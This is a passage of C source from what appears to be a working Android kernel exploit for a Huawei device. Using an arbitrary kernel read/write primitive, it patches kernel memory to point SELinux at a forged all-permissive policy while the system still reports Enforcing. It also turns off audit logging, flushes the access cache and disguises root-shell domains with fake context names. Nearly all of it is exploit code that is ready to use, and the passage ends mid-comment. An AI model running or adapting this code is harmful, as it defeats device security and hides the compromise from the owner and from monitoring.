  if ((blk == h->blk || hvc_forge(h, blk) == 0) &&
      pread(h->fd, out, len, (off_t)(va & 0xffffffULL)) == (ssize_t)len)
    rc = 0;
  else
    h->blk = (uintptr_t)~0ULL;
  g_cfg_lock_leave();
  return rc;
}

static int hvc_write_at(struct hvc_rw *h, uintptr_t va, const void *data,
                        size_t len) {
  uintptr_t blk = va & ~0xffffffULL;
  int rc = -1;
  g_cfg_lock_enter();
  if ((blk == h->blk || hvc_forge(h, blk) == 0) &&
      pwrite(h->fd, data, len, (off_t)(va & 0xffffffULL)) == (ssize_t)len)
    rc = 0;
  else
    h->blk = (uintptr_t)~0ULL;
  g_cfg_lock_leave();
  return rc;
}

/* Locate order-3 blocks we GENUINELY own.  The reclaim sent the same 64KB
 * payload through the held socketpairs, so every captured frag page carries
 * the fake-fops table bytes at +0x180; the slots at +0x08/+0x10 were mutated
 * post-send on the captured page only, so the signature starts at +0x1a0.
 * Blocks whose skbs are still queued (never drained) are pinned ours for the
 * life of the relay -- unlike page_base+0x9350.. , whose read-back "verify"
 * passed while the pages were actually foreign (order3_hold_end released the
 * absorb pile): the vtn array tail got recycled and strlen(NULL) oopsed in
 * context_struct_to_string (hiview, pstore 337s).  Verify via struct page
 * (mm_types.h: mapping@0x08, _mapcount@0x18, _refcount@0x1c): OURS iff
 * refcount>=1 (buddy-freed => 0), mapcount==-1 (unmapped frag), mapping==0
 * (not slab/page-cache/anon).  Returns up to `want` 32KB-aligned VAs. */
extern uintptr_t phys_memstart;
extern uintptr_t vmemmap_runtime;
int resolve_vmemmap_base(int fd); /* pipe.c: from mem_section[]; called by
                                   * hvc3_find_owned.  Fails on WLZ: the
                                   * section-array roots are kmalloc'd (8B
                                   * align) but relaxing the page-align gate
                                   * accepted a bogus chunk -> wrong base ->
                                   * calibration fault.  Needs value-level
                                   * validation before adoption. */

static int hvc3_page_held(int fd, uintptr_t va) {
  /* the compile-time VMEMMAP_START constant is NOT valid on this kernel
   * (reading it oopsed copy_to_user at ffffffff03600000, pmd=0, pstore
   * 415s): use ONLY the runtime-discovered sparsemem base, and bound the
   * pfn to the 8 GB part so a wrong phys_memstart cannot escape it. */
  if (!vmemmap_runtime)
    return 0;
  uintptr_t pfn = (va - DIRECT_MAP_BASE + phys_memstart) >> 12;
  if (pfn >= 0x200000)
    return 0;
  uintptr_t page = vmemmap_runtime + pfn * STRUCT_PAGE_SIZE;
  /* v5.10 struct page: mapping@0x18, index@0x20, private@0x28,
   * _mapcount@0x30 (u32), _refcount@0x34 (u32).  The old 0x08/0x18/0x1c
   * offsets are the pre-5.10 layout and only ever matched by accident. */
  uint64_t mapping = kernel_read64(fd, page + STRUCT_SLAB_CACHE_OFF);
  uint64_t mr = kernel_read64(fd, page + STRUCT_PAGE_TYPE_OFF);
  uint32_t mapcount = (uint32_t)mr;
  uint32_t refcount = (uint32_t)(mr >> 32);
  return mapping == 0 && mapcount == 0xffffffffu && refcount >= 1 &&
         refcount < 0x10000;
}

/* System RAM ranges from /proc/iomem: the configfs read is a plain
 * copy_to_user from the (already-mapped) linear VA, so a block that falls
 * in a hole between banks faults the kernel.  Scan may only touch phys
 * inside these ranges. */
#define IOMEM_MAX 32
static uintptr_t iomem_lo[IOMEM_MAX], iomem_hi[IOMEM_MAX];
static int iomem_cnt;

static void hvc3_iomem_init(void) {
  if (iomem_cnt)
    return;
  FILE *fp = fopen("/proc/iomem", "r");
  if (!fp)
    return;
  char line[256];
  while (fgets(line, sizeof(line), fp) && iomem_cnt < IOMEM_MAX) {
    if (!strstr(line, "System RAM"))
      continue;
    unsigned long long a, b;
    if (sscanf(line, "%llx - %llx", &a, &b) == 2) {
      iomem_lo[iomem_cnt] = (uintptr_t)a;
      iomem_hi[iomem_cnt] = (uintptr_t)b + 1;
      iomem_cnt++;
    }
  }
  fclose(fp);
}

static int hvc3_in_ram(uintptr_t phys) {
  if (!iomem_cnt)
    return 1; /* no table -> cannot filter; caller keeps other guards */
  for (int i = 0; i < iomem_cnt; i++)
    if (phys >= iomem_lo[i] && phys + 0x200000 <= iomem_hi[i])
      return 1;
  return 0;
}

static int hvc3_find_owned(struct hvc_rw *h, uintptr_t page_base,
                           uintptr_t out[4], int want) {
  static unsigned char sig[64];
  static unsigned char buf[0x200000];
  hvc3_iomem_init();
  if (!vmemmap_runtime)
    resolve_vmemmap_base(h->fd);
  /* calibrate: the order-3 block CONTAINING page_base is provably ours
   * (captured skb frag; test the head page -- tails carry no refcount).
   * If the held-test cannot see THAT, the vmemmap base is bogus -> trust
   * nothing, skip rename. */
  uintptr_t pb_head = page_base & ~0x7fffULL;
  if (!vmemmap_runtime || !hvc3_page_held(h->fd, pb_head)) {
    pr_warning("hvc3: vmemmap unverified (runtime=%016llx head=%016llx) "
               "-- no owned scan\n",
               (unsigned long long)vmemmap_runtime,
               (unsigned long long)pb_head);
    return 0;
  }
  if (hvc_read_at(h, page_base + 0x1a0, sig, 64) != 0)
    return 0;
  int found = 0;
  uintptr_t lo = (page_base > 0x2000000ULL) ? (page_base - 0x2000000ULL)
                                            : 0;
  lo &= ~0xffffffULL;
  uintptr_t hi = (page_base + 0x2000000ULL) & ~0xffffffULL;
  /* never read past the linear map of RAM (8 GB part): unmapped linear VA
   * would fault inside our own pwrite path */
  uintptr_t rend = DIRECT_MAP_BASE + 0x1f0000000ULL;
  if (hi > rend)
    hi = rend;
  for (uintptr_t blk = lo; blk <= hi && found < want; blk += 0x200000) {
    uintptr_t phys = blk - DIRECT_MAP_BASE + phys_memstart;
    if (!hvc3_in_ram(phys))
      continue; /* bank hole: copy_to_user would fault */
    if (hvc_read_at(h, blk, buf, sizeof(buf)) != 0)
      continue;
    for (uintptr_t off = 0; off + 0x1a0 + 64 <= sizeof(buf); off += 0x8000) {
      if (memcmp(buf + off + 0x1a0, sig, 64) != 0)
        continue;
      uintptr_t cand = blk + off;
      if (cand == page_base || (cand > page_base && cand - page_base < 0x10000))
        continue; /* keep block0 and its neighbor (stamp zone) intact */
      if (!hvc3_page_held(h->fd, cand))
        continue; /* signature survived but page is back on buddy */
      int dup = 0;
      for (int i = 0; i < found; i++) {
        if (out[i] == cand)
          dup = 1;
      }
      if (!dup) {
        out[found++] = cand;
        if (found >= want)
          break;
      }
    }
  }
  return found;
}

static void hvc3_custom_ctx(struct hvc_rw *h, uintptr_t fake,
                            uintptr_t page_base, const unsigned char *pdb,
                            uint32_t init_type);

int g_exp64_pid; /* set by api.c on child completion */

/* Post-exploit PI cleanup: the waiter thread's task->pi_blocked_on still
 * references the consumed fake waiter on its frozen kernel stack.  A later
 * PI chain walk that reaches it re-enters our stale tree and oopses
 * (rt_mutex_adjust_prio_chain+0x1f8 ldar [x25], x25=[pi_state+0x38]=NULL,
 * victim = exp64 thread, pstore 389s).  Null the pointer through the
 * physical (hvc) path -- task_struct via copy_*_user trips HARDENED_USERCOPY.
 * Locate: leader task by pid via init_task.tasks@0x538/pid@0x640; thread
 * circle via thread_node (offset derived by matching tgid+comm); pi_blocked_on
 * by the stamped-waiter signature waiter+0x30 == fake_task (page_base+0x2380,
 * stack.c efds+16). */
static void hvc3_pi_cleanup(int fd, uintptr_t page_base, int child) {
  if (child <= 0)
    return;
  struct hvc_rw h = { .fd = fd, .blk = (uintptr_t)~0ULL };
  uintptr_t ft = page_base + 0x2380;
  uintptr_t it = canon_addr(SLIDE_INIT_TASK_IMAGE);
  uintptr_t L = 0;
  uint64_t nx = 0;
  if (hvc_read_at(&h, it + TS_TASKS_OFF, &nx, 8) != 0)
    return;
  for (int g = 0; g < 8192 && nx && nx != it + TS_TASKS_OFF; g++) {
    uintptr_t t = (uintptr_t)nx - 0x538;
    uint32_t pid = 0;
    if (hvc_read_at(&h, t + TS_PID_OFF, &pid, 4) != 0)
      break;
    if ((int)pid == child) {
      L = t;
      break;
    }
    if (hvc_read_at(&h, (uintptr_t)nx, &nx, 8) != 0)
      break;
  }
  if (!L) {
    pr_warning("pi_clean: leader pid=%d not found\n", child);
    return;
  }
  int tn = -1;
  for (int off = 0x540; off < 0x7f0; off += 8) {
    uint64_t e = 0;
    uint32_t tgid = 0;
    char cm[16];
    if (hvc_read_at(&h, L + off, &e, 8) != 0 || !e || e == L + (uint64_t)off)
      continue;
    uintptr_t T = (uintptr_t)e - off;
    if (hvc_read_at(&h, T + TS_TGID_OFF, &tgid, 4) != 0 || (int)tgid != child)
      continue;
    memset(cm, 0, sizeof(cm));
    if (hvc_read_at(&h, T + TS_COMM_OFF, cm, 15) != 0)
      continue;
    if (strncmp(cm, "cve-exp64", 9) == 0) {
      tn = off;
      break;
    }
  }
  if (tn < 0) {
    pr_warning("pi_clean: thread_node offset not found\n");
    return;
  }
  int nulled = 0;
  uint64_t e = 0;
  if (hvc_read_at(&h, L + tn, &e, 8) != 0)
    return;
  for (int g = 0; g < 64 && e && (uintptr_t)(e - tn) != L; g++) {
    uintptr_t T = (uintptr_t)e - tn;
    /* Fast path: task_struct->pi_blocked_on is known to sit at +0x900 on
     * this build.  Only fall back to the blind window when that slot does
     * not hold our stamped waiter (saves ~120 hvc reads per task). */
    uint64_t P = 0, tk = 0;
    if (hvc_read_at(&h, T + TS_PI_BLOCKED_ON_OFF, &P, 8) == 0 &&
        P >= 0xffffff8000000000ULL && P < 0xffffffc000000000ULL &&
        hvc_read_at(&h, (uintptr_t)P + FAKE_WAITER_TASK_OFF, &tk, 8) == 0 && tk == ft) {
      uint64_t zero = 0;
      if (hvc_write_at(&h, T + TS_PI_BLOCKED_ON_OFF, &zero, 8) == 0) {
        uint64_t chk = 1;
        hvc_read_at(&h, T + TS_PI_BLOCKED_ON_OFF, &chk, 8);
        if (!chk) {
          pr_success("pi_clean: task %016llx pi_blocked_on@+0x%x nulled\n",
                     (unsigned long long)T, 0x900);
          nulled++;
        }
      }
      if (hvc_read_at(&h, (uintptr_t)e, &e, 8) != 0)
        break;
      continue;
    }
    for (int po = 0x818; po < 0xD00; po += 8) {
      uint64_t P = 0, tk = 0;
      if (po == 0x900) /* already probed above */
        continue;
      if (hvc_read_at(&h, T + po, &P, 8) != 0)
        break;
      if (P < 0xffffff8000000000ULL || P >= 0xffffffc000000000ULL)
        continue;
      if (hvc_read_at(&h, (uintptr_t)P + FAKE_WAITER_TASK_OFF, &tk, 8) != 0)
        continue;
      if (tk == ft) {
        uint64_t zero = 0;
        if (hvc_write_at(&h, T + po, &zero, 8) == 0) {
          uint64_t chk = 1;
          hvc_read_at(&h, T + po, &chk, 8);
          if (!chk) {
            pr_success("pi_clean: task %016llx pi_blocked_on@+0x%x nulled\n",
                       (unsigned long long)T, po);
            nulled++;
          }
        }
        break;
      }
    }
    if (hvc_read_at(&h, (uintptr_t)e, &e, 8) != 0)
      break;
  }
  pr_info("pi_clean: done nulled=%d\n", nulled);
}

/* -------------------------------------------------------------------------
 * Persistent kernel scratch page.
 *
 * The fake policydb and the fabricated SELinux cred blob must NOT live in
 * pages that are only pinned by a user process: every USB reconfiguration
 * makes init kill adbd's whole process cgroup (pstore 267s: slub BUG in
 * put_cred_rcu; pstore 73s: symtab_search UAF after the keeper died).  Both
 * kernel pointers (selinux_state.policy, cred->security) then referenced
 * freed/reused pages.
 *
 * Claim one all-zero page inside the kernel image .bss instead.  It belongs
 * to the kernel image, is never reclaimed, and survives the keeper/worker.
 *
 * Layout of the claimed 4KB page:
 *   0x000  struct selinux_policy fake head (first 8 bytes zero)
 *   0x008  policydb header copy (0x800)
 *   0x808  up to 12 permissive ebitmap nodes (12 * 0x40)
 *   0xB40  fabricated task_security_struct (0x40)
 *   0xF00  ownership magic
 * ------------------------------------------------------------------------- */
#define SCR_POLICY_OFF 0x000
#define SCR_PDB_OFF    0x008
#define SCR_NODES_OFF  0x808
#define SCR_TSEC_OFF   0xB40
#define SCR_MAGIC_OFF  0xF00
#define SCR_MAGIC      0x5343525F44425031ULL

static uintptr_t g_pdb_scratch;

static int scr_page_ok(struct hvc_rw *h, uintptr_t va) {
  uint64_t m = 0;
  if (hvc_read64(h, va + SCR_MAGIC_OFF, &m) == 0 && m == SCR_MAGIC)
    return 1;
  static unsigned char z[0x1000];
  if (hvc_read_at(h, va, z, sizeof(z)) != 0)
    return 0;
  for (size_t i = 0; i < sizeof(z); i++) {
    if (z[i])
      return 0;
  }
  return 1;
}

static uintptr_t hvc3_scratch(int fd) {
  if (g_pdb_scratch)
    return g_pdb_scratch;
  struct hvc_rw h = { .fd = fd, .blk = (uintptr_t)~0ULL };
  /* Preferred scratch: .bss pages that are alignment PADDING between two
   * adrp-referenced objects (both neighbour pages referenced, this one not).
   * Offline scan of the shipped image: a page with no adrp target can still
   * lie INSIDE a large multi-page object (the old pick 0x42ed000 sat inside
   * the object based at 0x42e8000 and was overwritten by lazy kernel init at
   * ~310s -> security_compute_av NULL deref).  Isolated padding pages belong
   * to no object, so the kernel never writes them.  Highest first. */
  static const uintptr_t scr_prefer[] = {
    0x42da000ULL, 0x42d1000ULL, 0x41ac000ULL,
    0x41a5000ULL, 0x4196000ULL, 0x418e000ULL,
  };
  for (size_t i = 0; i < sizeof(scr_prefer) / sizeof(scr_prefer[0]); i++) {
    uintptr_t va = canon_addr(KIMAGE_TEXT_BASE + scr_prefer[i]);
    if (!scr_page_ok(&h, va))
      continue;
    usleep(500000);
    if (!scr_page_ok(&h, va))
      continue;
    uint64_t m = SCR_MAGIC;
    if (hvc_write_at(&h, va + SCR_MAGIC_OFF, &m, sizeof(m)) != 0)
      continue;
    g_pdb_scratch = va;
    pr_success("hvc3: persistent scratch=%016llx (kernel .bss padding)\n",
               (unsigned long long)va);
    return va;
  }
  uintptr_t lo = canon_addr(KIMAGE_TEXT_BASE + DATA_DUMP_LO);
  /* DATA_DUMP_HI is __bss_stop.  Start with the last page that ends at or
   * before __bss_stop: the page containing __bss_stop itself may share its
   * tail with whatever the linker/bootloader placed after the image (writing
   * there panicked immediately in the first test). */
  uintptr_t hi = canon_addr(KIMAGE_TEXT_BASE + DATA_DUMP_HI) & ~0xfffULL;
  if (hi >= lo + 0x1000)
    hi -= 0x1000;
  /* Only look at the tail of .bss: highest chance of pure alignment padding,
   * and we never touch the live selinux_state/avc pages. */
  if (hi > lo + 0x200000)
    lo = hi - 0x200000;
  uintptr_t banned_avc =
      canon_addr(KIMAGE_TEXT_BASE + SELINUX_AVC_OFF) & ~0xfffULL;
  uintptr_t banned_state =
      canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF) & ~0xfffULL;
  for (uintptr_t va = hi; va > lo; va -= 0x1000) {
    if (va == banned_avc || va == banned_state)
      continue;
    if (!scr_page_ok(&h, va))
      continue;
    /* A kernel allocation could still touch it later; require it to stay
     * untouched for 0.5s before claiming it. */
    usleep(500000);
    if (!scr_page_ok(&h, va))
      continue;
    uint64_t m = SCR_MAGIC;
    if (hvc_write_at(&h, va + SCR_MAGIC_OFF, &m, sizeof(m)) != 0)
      continue;
    g_pdb_scratch = va;
    pr_success("hvc3: persistent scratch=%016llx (kernel .bss)\n",
               (unsigned long long)va);
    return va;
  }
  pr_warning("hvc3: no persistent .bss scratch; held pages stay (UNSAFE)\n");
  return 0;
}

/* Fake-policydb redirect (the WORKING real-permission path -- pool unregister
 * proven impossible on this boot).  Copies the policydb header (pool,
 * RO+readable) to our page, injects a DENSE permissive ebitmap (every primary
 * type), then repoints selinux_state.policy (.data, writable) at the fake and
 * flushes the AVC cache.  Kernel computes every future decision through OUR
 * permissive bits; getenforce stays Enforcing. */
static void hvc3_fake_policydb(int fd, uintptr_t page_base, uint64_t policy,
                              uint32_t init_type) {
  struct hvc_rw h = { .fd = fd, .blk = (uintptr_t)~0ULL };
  /* The redirect target is global for the whole kernel, so it must live in
   * memory that no dead process can free.  Prefer the persistent .bss page. */
  uintptr_t fake = hvc3_scratch(fd);
  if (!fake) {
    fake = (page_base + 0x4000) & ~0xfffULL;
  }
  static unsigned char pdb[0x800];
  int rok = (hvc_read_at(&h, (uintptr_t)policy, pdb, 0x400) == 0) &&
            (hvc_read_at(&h, (uintptr_t)policy + 0x400, pdb + 0x400,
                        0x400) == 0);
  pr_info("hvc3: policydb hdr read ok=%d (policy=%016llx)\n", rok,
          (unsigned long long)policy);
  if (!rok) {
    return;
  }
  /* DENSE permissive: every primary type permissive (getenforce stays 1, but
   * compute_av's permissive_map check passes for ALL domains -- init exec
   * AND every landing domain after real type_transitions: toolbox/shell/...).
   * nprim = p_types.nprim: symtab[3] @ pdb+0x60 (hashtab {htable, size@+8lo,
   * nel@+8hi} then nprim@+16) -> pdb+0x70 (device dump: 0xee8 = 3816). */
  uint32_t nprim = 0;
  memcpy(&nprim, pdb + 0x70, 4);
  if (nprim < 200 || nprim > 4096) {
    nprim = 0;
  }
  if (nprim) {
    pr_info("hvc3: nprim=%u at pdb+0x70\n", nprim);
  }
  if (!nprim) {
    nprim = 2048; /* safe default: 6 nodes */
    pr_info("hvc3: nprim fallback %u\n", nprim);
  }
  int nn = (int)((nprim + 383) / 384);
  if (nn > 12) {
    nn = 12;
    nprim = (uint32_t)nn * 384;
  }
  uint32_t nstart[12];
  static uint64_t nmask[12][6];
  for (int i = 0; i < nn; i++) {
    nstart[i] = (uint32_t)i * 384u;
    for (int u = 0; u < 6; u++) {
      uint64_t w = ~0ULL;
      uint32_t top = nprim - nstart[i]; /* bits valid in this node */
      if (top >= 384) {
        nmask[i][u] = w;
      } else if (u * 64 >= top) {
        nmask[i][u] = 0;
      } else if ((u + 1) * 64 <= top) {
        nmask[i][u] = w;
      } else {
        nmask[i][u] = (top % 64) == 0 ? w : ((1ULL << (top % 64)) - 1);
      }
    }
    pr_info("hvc3: permissive node[%d] start=%u all-bits\n", i, nstart[i]);
  }
  uintptr_t node_base = fake + SCR_NODES_OFF;
  for (int i = 0; i < nn; i++) {
    unsigned char ebn[0x40];
    memset(ebn, 0, sizeof(ebn));
    uint64_t next =
        (i + 1 < nn) ? (uint64_t)(node_base + (i + 1) * 0x40) : 0;
    put64(ebn, 0x00, next);
    for (int u = 0; u < 6; u++)
      put64(ebn, 0x08 + u * 8, nmask[i][u]);
    put64(ebn, 0x38, nstart[i]);
    hvc_write_at(&h, node_base + i * 0x40, ebn, sizeof(ebn));
    uint64_t rb = 0;
    hvc_read64(&h, node_base + i * 0x40 + 0x38, &rb);
    pr_info("hvc3: node[%d]@%016llx start=%u next=%016llx m0=%016llx rb=%016llx\n",
            i, (unsigned long long)(node_base + i * 0x40),
            nstart[i], (unsigned long long)next,
            (unsigned long long)nmask[i][0],
            (unsigned long long)rb);
  }
  /* security_compute_av @0x108faa90: x21 = ldar [state+0x50] = the policy
   * struct itself (buffer base pdb), and it reads ebitmap.maps at x21+0x238,
   * .nprim at x21+0x240 (policydb is embedded at +8: DWARF permissive_map
   * @policydb+0x230 == pdb+0x238).  context_struct_to_string instead gets
   * policydb = policy+8 and reads sym_val_to_name at +0xe8 == pdb+0xf0. */
  put64(pdb, 0x238, (uint64_t)node_base); /* ebitmap.maps */
  put32(pdb, 0x240, nstart[nn - 1] + 384u); /* ebitmap.nprim */
  uint64_t zero = 0;
  hvc_write_at(&h, fake, &zero, 8);
  int wok = (hvc_write_at(&h, fake + 8, pdb, 0x400) == 0) &&
            (hvc_write_at(&h, fake + 0x408, pdb + 0x400, 0x400) == 0);
  uint64_t fk = fake + 8; /* policy->policydb lives at +8 */
  uintptr_t st_a3 = canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
  uint64_t chk = 0;
  hvc_write_at(&h, st_a3 + SELINUX_POLICY_OFF, &fk, 8);
  hvc_read64(&h, st_a3 + SELINUX_POLICY_OFF, &chk);
  pr_info("hvc3: fake=%016llx writes_ok=%d state.policy %016llx -> %016llx\n",
          (unsigned long long)fake, wok,
          (unsigned long long)policy, (unsigned long long)chk);
  if (chk == fk) {
    /* Silence audit_initialized & audit_enabled BEFORE flushing AVC so
     * permissive AVC misses never trigger audit_log / logd.auditd storms. */
    uint64_t audit_zero = 0;
    hvc_write_at(&h, canon_addr(KIMAGE_TEXT_BASE + AUDIT_INITIALIZED_OFF),
                 &audit_zero, sizeof(audit_zero));
    uint32_t big_thr = 0x0f000000u;
    uintptr_t avc_a = canon_addr(KIMAGE_TEXT_BASE + SELINUX_AVC_OFF);
    hvc_write_at(&h, avc_a, &big_thr, sizeof(big_thr));
    unsigned char zeros[4096];
    memset(zeros, 0, sizeof(zeros));
    int fr = hvc_write_at(&h, avc_a + AVC_SLOTS_OFF, zeros, sizeof(zeros));
    uint32_t z_nodes = 0;
    hvc_write_at(&h, avc_a + AVC_ACTIVE_NODES_OFF, &z_nodes, sizeof(z_nodes));
    pr_info("hvc3: avc flush rc=%d\n", fr);
    pr_success("hvc3: redirect live (nprim=%u nodes=%d ALL permissive)\n",
               nprim, nn);
    hvc3_custom_ctx(&h, fake, page_base, pdb, init_type);
  }
}

/* Custom context display via the fake policydb's SYM_TYPES val_to_name
 * array (mechanism "b").  Mechanism "a" (sidtab node context.str/len) is
 * BLOCKED on this kernel: security_sid_to_context_core @0x108fbe00 inlines
 * sidtab_entry_to_string and at 0x108fc0f4 checks entry+0x14 (context.len);
 * a NON-ZERO len falls through to 0x108fc0fc, which swaps the entry for
 * sidtab->isids[2] (add x24, x22, #0x140) -- Huawei hardening prints
 * "u:object_r:unlabeled:s0" for any str-carrying context (verified on
 * device).  So we let context_struct_to_string @0x108f99e4 take its normal
 * path instead: sym_name(p, SYM_TYPES, type-1) reads
 * p->sym_val_to_name[3][type-1] (policydb DWARF: symtab[8]@16,
 * sym_val_to_name[8]@208, SYM_TYPES=3 -> nprim @pdb+0x68, array ptr
 * @pdb+0xe8).  The fake policydb header is OUR page, so we copy the real
 * type-name array (pool, RO+readable) into our page, repoint pdb+0xe8 at
 * the copy, and replace the name pointers for the landing domains
 * (init/shell/toolbox/su) with one shared "u:r:<name>:s0" string.
 * Enforcement is untouched: avc keys on numeric SIDs, string->sid lookups
 * use the symtab HASHTAB (not val_to_name), and the sidtab nodes keep
 * their ids, so no context resolution or grant changes.
 * Buffer-relative offsets (pdb = copy of the selinux_policy struct,
 * policydb = pdb + 8, device-verified via SVC_CTX_DEBUG dump):
 *   symtab[3] @ pdb+0x60 {htable, size@+0x68lo, nprim@+0x6c}
 *   sym_val_to_name[SYM_TYPES] @ pdb+0xf0 (points at the type-name ptrs) */
static void hvc3_custom_ctx(struct hvc_rw *h, uintptr_t fake,
                            uintptr_t page_base, const unsigned char *pdb,
                            uint32_t init_type) {
  const char *name = getenv("SVC_CTX_NAME");
  if (!name) {
    name = "off";
  }
  if (strcmp(name, "off") == 0) {
    pr_info("hvc3: ctx display disabled (SVC_CTX_NAME=off)\n");
    return;
  }
  /* The display rename keeps a 30KB type-name array and its string in
   * reclaimed held pages; that is exactly the lifetime bug we removed for
   * the policydb.  Keep it opt-in and documented. */
  if (!getenv("SVC_CTX_UNSAFE")) {
    pr_warning("hvc3: ctx display needs SVC_CTX_UNSAFE=1 (page-backed vtn "
               "array); staying off\n");
    return;
  }
  uint32_t nprim = 0;
  uint64_t arr = 0;
  if (getenv("SVC_CTX_DEBUG")) {
    /* policydb = state.policy + 8 (verified in security_sid_to_context_core:
     * sidtab = [policy], policydb = policy+8), so buffer-relative offsets are
     * +8.  Dump the header + probe every 8-byte pointer candidate to find
     * the SYM_TYPES val_to_name array empirically. */
    for (uint32_t x = 0x40; x < 0x120; x += 8) {
      uint64_t v;
      memcpy(&v, pdb + x, 8);
      char line[192];
      int ln = snprintf(line, sizeof(line), "ctxdbg: pdb+0x%x = %016llx",
                        x, (unsigned long long)v);
      if ((v >> 48) == 0xffffULL) {
        char probe[4][16];
        int okc = 0;
        for (int e = 0; e < 4; e++) {
          memset(probe[e], 0, 16);
          uint64_t np = 0;
          if (hvc_read_at(h, (uintptr_t)v + (uint64_t)e * 8, &np, 8) == 0 &&
              (np >> 48) == 0xffffULL &&
              hvc_read_at(h, (uintptr_t)np, probe[e], 15) == 0) {
            int pr = 1;
            for (int k = 0; k < 15 && probe[e][k]; k++) {
              if ((unsigned char)probe[e][k] < 32 ||
                  (unsigned char)probe[e][k] > 126) {
                pr = 0;
              }
            }
            if (pr) {
              okc++;
            }
          }
        }
        if (okc && ln > 0 && ln < (int)sizeof(line) - 80) {
          snprintf(line + ln, sizeof(line) - (size_t)ln, "  PTR[%s %s %s %s]",
                   probe[0], probe[1], probe[2], probe[3]);
        }
      }
      pr_info("%s\n", line);
    }
    return; /* debug pass: dump only, no writes */
  }
  memcpy(&nprim, pdb + 0x70, 4);
  memcpy(&arr, pdb + 0xf0, 8);
  if (nprim < 200 || nprim > 4096 || (arr >> 48) != 0xffffULL) {
    pr_warning("hvc3: ctx skipped (nprim=%u arr=%016llx)\n", nprim,
               (unsigned long long)arr);
    return;
  }
  static uint64_t tbuf[4096];
  int rdok = 1;
  for (uint32_t i = 0; i < nprim && rdok; i += 256) {
    uint32_t n = (nprim - i > 256) ? 256 : nprim - i;
    if (hvc_read_at(h, (uintptr_t)arr + (uintptr_t)i * 8,
                    tbuf + i, (size_t)n * 8) != 0) {
      rdok = 0;
    }
  }
  if (!rdok) {
    pr_warning("hvc3: ctx array read failed\n");
    return;
  }
  /* the array slot holds the bare TYPE name; context_struct_to_string
   * assembles "user:role:type" + mls itself -> "u:r:ksu:s0" */
  char ctx[48];
  int cl = snprintf(ctx, sizeof(ctx), "%s", name);
  if (cl <= 0 || cl >= 32 || strpbrk(name, ": \t\n/")) {
    pr_warning("hvc3: ctx name invalid\n");
    return;
  }
  uintptr_t strva = page_base + 0x2c00; /* free: ebitmap ends @0x2a80 */
  /* OWNED backing (see hvc3_find_owned): array in one held frag block,
   * symtab bucket copy in another.  page_base+0x5000 was NOT ours beyond
   * ~0x9350 -- the vtn tail got recycled under us (hiview strlen oops). */
  uintptr_t owned[4] = {0};
  int nowned = hvc3_find_owned(h, page_base, owned, 2);
  if (nowned < 2) {
    pr_warning("hvc3: ctx no owned backing (found=%d) -- keeping real "
               "names\n", nowned);
    return;
  }
  uintptr_t tabva = owned[0]; /* vtn copy: nprim*8 <= 30528 < 32768 */
  pr_info("hvc3: ctx owned blocks %016llx %016llx\n",
          (unsigned long long)owned[0], (unsigned long long)owned[1]);
  unsigned char sbuf[64];
  memset(sbuf, 0, sizeof(sbuf));
  memcpy(sbuf, ctx, (size_t)cl + 1);
  if (hvc_write_at(h, strva, sbuf, sizeof(sbuf)) != 0) {
    pr_warning("hvc3: ctx string write failed\n");
    return;
  }
  /* Name-scan the copied array (strings live in the readable pool blob)
   * and rename our own landing domains; every other type keeps its real
   * name pointer, so the rest of the system displays unchanged. */
  static const char *want[] = {"init", "shell", "toolbox", "su"};
  uint32_t rt[8];
  int renamed = 0;
  for (uint32_t i = 0; i < nprim; i++) {
    int hit = (i + 1 == init_type);
    if (!hit && tbuf[i] && (tbuf[i] >> 48) == 0xffffULL) {
      char nm[16];
      memset(nm, 0, sizeof(nm));
      if (hvc_read_at(h, (uintptr_t)tbuf[i], nm, 15) == 0) {
        for (size_t w = 0; w < sizeof(want) / sizeof(want[0]); w++) {
          if (strcmp(nm, want[w]) == 0) {
            hit = 1;
            break;
          }
        }
      }
    }
    if (hit) {
      tbuf[i] = (uint64_t)strva;
      if (renamed < (int)(sizeof(rt) / sizeof(rt[0]))) {
        rt[renamed] = i + 1;
      }
      renamed++;
    }
  }
  int nrt = renamed > (int)(sizeof(rt) / sizeof(rt[0]))
                ? (int)(sizeof(rt) / sizeof(rt[0])) : renamed;
  if (!renamed) {
    pr_warning("hvc3: ctx renamed nothing (init_type=%u)\n", init_type);
    return;
  }
  /* Verified write with rollback: the reclaimed extent beyond the stamp area
   * (~0x9350) is NOT guaranteed ours -- a blind 30KB array write spilled into
   * foreign kernel memory, producing a garbage name pointer that oopsed
   * strlen in context_struct_to_string minutes later (pid1, pstore 613s).
   * For each chunk: save original, write, read back; on ANY mismatch restore
   * every written chunk and abort (no vtn redirect => no bad pointers). */
  static uint64_t obuf[256];
  int wok = 1;
  for (uint32_t i = 0; i < nprim && wok; i += 256) {
    uint32_t n = (nprim - i > 256) ? 256 : nprim - i;
    if (hvc_read_at(h, tabva + (uintptr_t)i * 8, obuf, (size_t)n * 8) != 0) {
      wok = 0;
      break;
    }
    if (hvc_write_at(h, tabva + (uintptr_t)i * 8, tbuf + i,
                     (size_t)n * 8) != 0) {
      hvc_write_at(h, tabva + (uintptr_t)i * 8, obuf, (size_t)n * 8);
      wok = 0;
      break;
    }
    static uint64_t vbuf[256];
    if (hvc_read_at(h, tabva + (uintptr_t)i * 8, vbuf, (size_t)n * 8) != 0 ||
        memcmp(vbuf, tbuf + i, (size_t)n * 8) != 0) {
      hvc_write_at(h, tabva + (uintptr_t)i * 8, obuf, (size_t)n * 8);
      wok = 0;
      pr_warning("hvc3: ctx VERIFY FAIL at i=%u (owned %016llx)\n", i,
                 (unsigned long long)owned[0]);
      break;
    }
  }
  if (!wok) {
    pr_warning("hvc3: ctx rename ABORTED (verified write failed; permissive "
               "redirect unaffected, display keeps real names)\n");
    return;
  }
  /* fake policydb = fake+16; sym_val_to_name[SYM_TYPES] at policydb+0xe8 */
  uint64_t tv = (uint64_t)tabva;
  /* `fake` is passed in: the persistent .bss page when available. */
  /* --- symtab injection: make the new name resolve in context->sid -------
   * symtab_search @ffffffc0108f56c0 (disassembled):
   *   symtab = { node **table @0 ; u32 size @8 ; u32 nprim @12 ; u32 nel @16 }
   *   node   = { const void *key @0 ; void *data @8 ; node *next @0x10 }
   *   bucket = str_hash(name) & (size-1);  str_hash: h = rol32(h,4) ^ c
   * Without this, sid->string returns the renamed type but string->sid
   * fails -EINVAL: property service rejects init's OWN init.svc.* writes
   * (err 0x18), servicemanager filters listServices to 0, zygote cannot
